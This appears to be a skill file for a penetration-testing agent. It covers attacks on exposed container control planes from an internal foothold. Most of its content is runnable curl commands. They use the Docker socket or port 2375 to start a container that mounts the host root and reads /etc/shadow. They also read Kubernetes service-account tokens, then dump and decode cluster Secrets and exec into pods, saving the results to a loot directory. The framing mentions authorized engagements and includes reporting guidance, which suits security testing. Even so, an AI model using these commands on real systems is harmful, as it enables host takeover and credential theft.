---
name: "container-api-attack"
description: "Attack exposed container control planes from an internal foothold - Docker Engine API over unix socket or tcp/2375, and Kubernetes API via leaked service-account tokens - to prove host compromise or read…"
---
# Container control planes: Docker API and Kubernetes API

Two internal services are effectively "root of the host" or "admin of the
cluster" when reachable: the Docker Engine API and the Kubernetes API with a
token. Both are HTTP APIs, so `curl` is the whole toolchain; the container
already has `curl`, `jq`, `python3` and `socat`.

Proof bar: a `curl` response proving host command execution (`POST
/containers/.../exec`), a host filesystem mount read through a new container,
or a Kubernetes Secret decoded to a credential. A listening port alone is a
signal.

## Docker Engine API — unix socket (local privilege escalation)

Path is `/var/run/docker.sock` inside a container (mount the socket only when
the engagement authorizes it; otherwise use it on the compromised host itself
through the foothold).

```bash
# is it there and what does it allow?
ls -l /var/run/docker.sock
curl -s --unix-socket /var/run/docker.sock http://localhost/version | jq .
curl -s --unix-socket /var/run/docker.sock http://localhost/info | jq '.Name,.ServerVersion,.DockerRootDir'
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | jq '.[]|{Id,Image,Names}'
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json | jq '.[]|.RepoTags'

# proof: run a container that mounts the host root and reads a host file
curl -s --unix-socket /var/run/docker.sock -H 'Content-Type: application/json' \
  -d '{"Image":"alpine:latest","Cmd":["sh","-c","id; ls /host; cat /host/etc/shadow | head -3"],
       "Binds":["/:/host:ro"],"AutoRemove":true}' \
  http://localhost/containers/create?name=pwn > /app/loot/docker-create.json
ID=$(jq -r .Id /app/loot/docker-create.json)
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/$ID/start
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/$ID/logs?stdout=1 | tr -d '\0' | tee /app/loot/docker-proof.txt
```

If the `alpine` image is not present and egress is blocked, reuse an image from
`/images/json` (e.g. the app image itself) and read `/host/etc/shadow` the same
way. A read-only mount of `/` is enough for proof; do not write to the host.

## Docker Engine API — tcp/2375 (2376 = TLS)

```bash
curl -s http://10.10.10.5:2375/version | jq .
curl -s http://10.10.10.5:2375/containers/json | jq '.[]|{Id,Image,Names}'
```
Same `containers/create` + `start` flow as above, only the URL changes. This is
a critical finding on its own: unauthenticated remote control of the engine.

## Kubernetes API

Token sources on a compromised pod/node (read-only):

```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
APISERVER=https://kubernetes.default.svc
```

Persist the token to `/app/loot/k8s.token` and query from the container when
the API server is reachable on the network:

```bash
TOKEN=$(cat /app/loot/k8s.token)
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/default/pods" | jq '.items[].metadata.name'
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/nodes" | jq '.items[].metadata.name'

# privilege check (self-access review)
curl -sk -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"kind":"SelfSubjectAccessReview","apiVersion":"authorization.k8s.io/v1","spec":{"resourceAttributes":{"verb":"get","resource":"secrets"}}}' \
  "$APISERVER/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" | jq .

# proof: read a Secret (base64 -> decoded credential)
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/default/secrets" \
  | jq -r '.items[]|.metadata.name' | head
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/default/secrets/<name>" \
  | jq -r '.data|to_entries[]|"\(.key)=\(.value)"' | while IFS= read -r l; do
      k=${l%%=*}; echo "$k=$(printf '%s' "${l#*=}" | base64 -d)"; done | tee /app/loot/k8s-secret.txt

# exec into a pod (proof of code execution) - websocket upgrade needs the pod's container name
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/default/pods/<pod>/exec?container=<c>&command=id&stdout=1" | head
```

For `exec` the API speaks WebSocket (`?command=id&stdout=1&stderr=1` plus
`Connection: Upgrade`); if curl returns 400/websocket errors, use Python's
`websocket-client` if available, or simply report a Secret read as the proof
and note exec as untested.

## Reporting

- Docker socket/tcp API reachable → critical: full host control.
- K8s token with `secrets:get` → high: credential at rest; with `pods:exec` →
  critical.
- Always state the exact request and the exact response excerpt in the finding.
